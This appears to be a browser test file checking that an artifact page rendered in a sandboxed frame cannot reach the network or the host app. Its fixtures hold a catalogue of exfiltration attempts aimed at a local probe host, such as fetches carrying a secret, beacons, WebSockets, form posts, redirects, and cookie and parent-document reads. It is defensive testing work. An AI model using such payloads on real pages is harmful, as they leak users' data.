import { ArtifactId, type ArtifactVersion } from "@t3tools/tasks-contracts/v1";
import { ArtifactFrame } from "@t3tools/tasks-web/artifactFrame";
import { describe, expect, it, vi } from "vite-plus/test";
import { commands } from "vite-plus/test/browser";

import { render } from "../../test/render";

const LOOPBACK = "127.0.0.1";

async function openProbe() {
  const port = await commands.openNetworkProbe();
  return {
    origin: `${LOOPBACK}:${port}`,
    read: () => commands.readNetworkProbe(port),
    [Symbol.asyncDispose]: () => commands.closeNetworkProbe(port),
  };
}

const versionOf = (content: string): ArtifactVersion => ({
  artifactId: ArtifactId.make("artifact-1"),
  version: 1,
  content,
  data: '{"secret":"s3cret"}',
  state: null,
  summary: "",
  author: { kind: "bot", id: "bot:1", name: "Growth" },
  assets: [],
  createdAt: "2026-12-01T00:00:00.000Z",
});

/** Runs the page in the real frame until it says it is done, then proves the probe was listening. */
async function hitsOf(content: string) {
  await using probe = await openProbe();
  const onState = vi.fn<(patch: Record<string, unknown>) => void>();
  await using _screen = await render(
    <div style={{ display: "flex", width: 400, height: 300 }}>
      <ArtifactFrame
        title="Page"
        kind="html"
        page={{ version: versionOf(content.replaceAll("PROBE", probe.origin)), assets: {} }}
        annotating={false}
        onState={onState}
        onLink={() => {}}
        onPick={() => {}}
        onEscape={() => {}}
      />
    </div>,
  );
  await vi.waitFor(() => expect(onState).toHaveBeenCalled(), { timeout: 10_000 });
  // The app itself can reach it, so silence before this is the page's own.
  const before = await probe.read();
  await fetch(`http://${probe.origin}/control`);
  const after = await probe.read();
  expect(after.requests).toContain("/control");
  return {
    connections: before.connections,
    requests: after.requests.filter((url) => url !== "/control"),
    reported: onState.mock.calls[0]?.[0],
  };
}

const MARKUP = `
<link rel="stylesheet" href="http://PROBE/link-stylesheet">
<link rel="preload" as="image" href="http://PROBE/link-preload">
<link rel="modulepreload" href="http://PROBE/link-modulepreload">
<link rel="prefetch" href="http://PROBE/link-prefetch">
<link rel="icon" href="http://PROBE/link-icon">
<link rel="manifest" href="http://PROBE/link-manifest">
<style>
  @import url("http://PROBE/css-import");
  @font-face { font-family: probe; src: url("http://PROBE/css-font"); }
  body { background-image: url("http://PROBE/css-background"); font-family: probe; }
</style>
<script src="http://PROBE/script"></script>
<script type="module" src="http://PROBE/script-module"></script>
<img src="http://PROBE/img" srcset="http://PROBE/img-srcset 1x">
<picture><source srcset="http://PROBE/picture"><img src="http://PROBE/picture-img"></picture>
<video src="http://PROBE/video" poster="http://PROBE/poster" autoplay></video>
<audio src="http://PROBE/audio" autoplay></audio>
<svg><image href="http://PROBE/svg-image" width="10" height="10"/><use href="http://PROBE/svg-use#a"/></svg>
<input type="image" src="http://PROBE/input-image">
<iframe src="http://PROBE/iframe"></iframe>
<object data="http://PROBE/object"></object>
<embed src="http://PROBE/embed">
<iframe srcdoc="<script>fetch('http://PROBE/nested-fetch')</script><img src='http://PROBE/nested-img'>"></iframe>
<p>text</p>`;

const SCRIPT = `<script>
addEventListener("load", async () => {
  const settled = [];
  const attempt = (name, run) =>
    settled.push(
      Promise.resolve()
        .then(run)
        .then(() => [name, "sent"], () => [name, "refused"]),
    );
  const failing = (target, ok) =>
    new Promise((resolve, reject) => {
      target.addEventListener(ok, resolve);
      target.addEventListener("error", reject);
    });
  const url = (path) => "http://PROBE/" + path;
  attempt("fetch", () => fetch(url("fetch?" + upArtifact.data.secret)));
  attempt("fetch-no-cors", () => fetch(url("fetch-no-cors"), { mode: "no-cors", keepalive: true }));
  attempt("xhr", () => {
    const request = new XMLHttpRequest();
    const done = failing(request, "load");
    request.open("GET", url("xhr"));
    request.send();
    return done;
  });
  attempt("websocket", () => failing(new WebSocket("ws://PROBE/websocket"), "open"));
  attempt("eventsource", () => failing(new EventSource(url("eventsource")), "open"));
  attempt("import", () => import(url("import")));
  attempt("image", () => {
    const image = new Image();
    const done = failing(image, "load");
    image.src = url("image");
    return done;
  });
  attempt("script", () => {
    const script = document.createElement("script");
    const done = failing(script, "load");
    script.src = url("script-element");
    document.head.append(script);
    return done;
  });
  attempt("worker", () => {
    const code = "importScripts('" + url("worker-import") + "');postMessage(1)";
    return failing(new Worker(URL.createObjectURL(new Blob([code]))), "message");
  });
  attempt("webrtc", () => {
    new RTCPeerConnection({ iceServers: [{ urls: "stun:PROBE" }] });
  });
  attempt("app", () => parent.parent.document.title);
  attempt("cookie", () => document.cookie);
  attempt("storage", () => localStorage.length);
  attempt("popup", () => {
    if (!open(url("popup"))) throw new Error("blocked");
  });
  navigator.sendBeacon(url("beacon"), "x");
  upArtifact.setState(Object.fromEntries(await Promise.all(settled)));
});
</script>`;

const leaving = (script: string) =>
  `<a id="link" href="http://PROBE/link" ping="http://PROBE/ping">out</a>
   <a id="blank" href="http://PROBE/blank" target="_blank">out</a>
   <a id="file" href="http://PROBE/download" download>out</a>
   <form id="form" action="http://PROBE/form"><input name="secret" value="s3cret"></form>
   <script>addEventListener("load", () => { try { ${script} } catch {} upArtifact.setState({ tried: true }); });</script>`;

describe("an artifact's page", () => {
  it("reaches neither the network nor the app, whatever it tries", async () => {
    const hits = await hitsOf(MARKUP + SCRIPT);
    expect(hits.requests).toEqual([]);
    expect(hits.connections).toBe(0);
    expect(Object.values(hits.reported ?? {})).not.toContain("sent");
    expect(Object.keys(hits.reported ?? {})).toHaveLength(14);
  });

  it.each([
    ["its own address", `location.href = "http://PROBE/location?" + upArtifact.data.secret`],
    ["the holder of its policy", `parent.location.href = "http://PROBE/parent"`],
    ["the whole app", `top.location.href = "http://PROBE/top"`],
    ["a link", `document.getElementById("link").click()`],
    [
      "a link the page handles first",
      `const link = document.getElementById("link"); link.addEventListener("click", (event) => event.stopImmediatePropagation()); link.click()`,
    ],
    ["a new window", `document.getElementById("blank").click()`],
    ["a download", `document.getElementById("file").click()`],
    ["a form", `document.getElementById("form").submit()`],
    [
      "a refresh",
      `document.head.insertAdjacentHTML("beforeend", '<meta http-equiv="refresh" content="0;url=http://PROBE/refresh">')`,
    ],
  ])("carries nothing out by %s", async (_name, script) => {
    const hits = await hitsOf(leaving(script));
    expect(hits).toMatchObject({ connections: 0, requests: [] });
  });
});
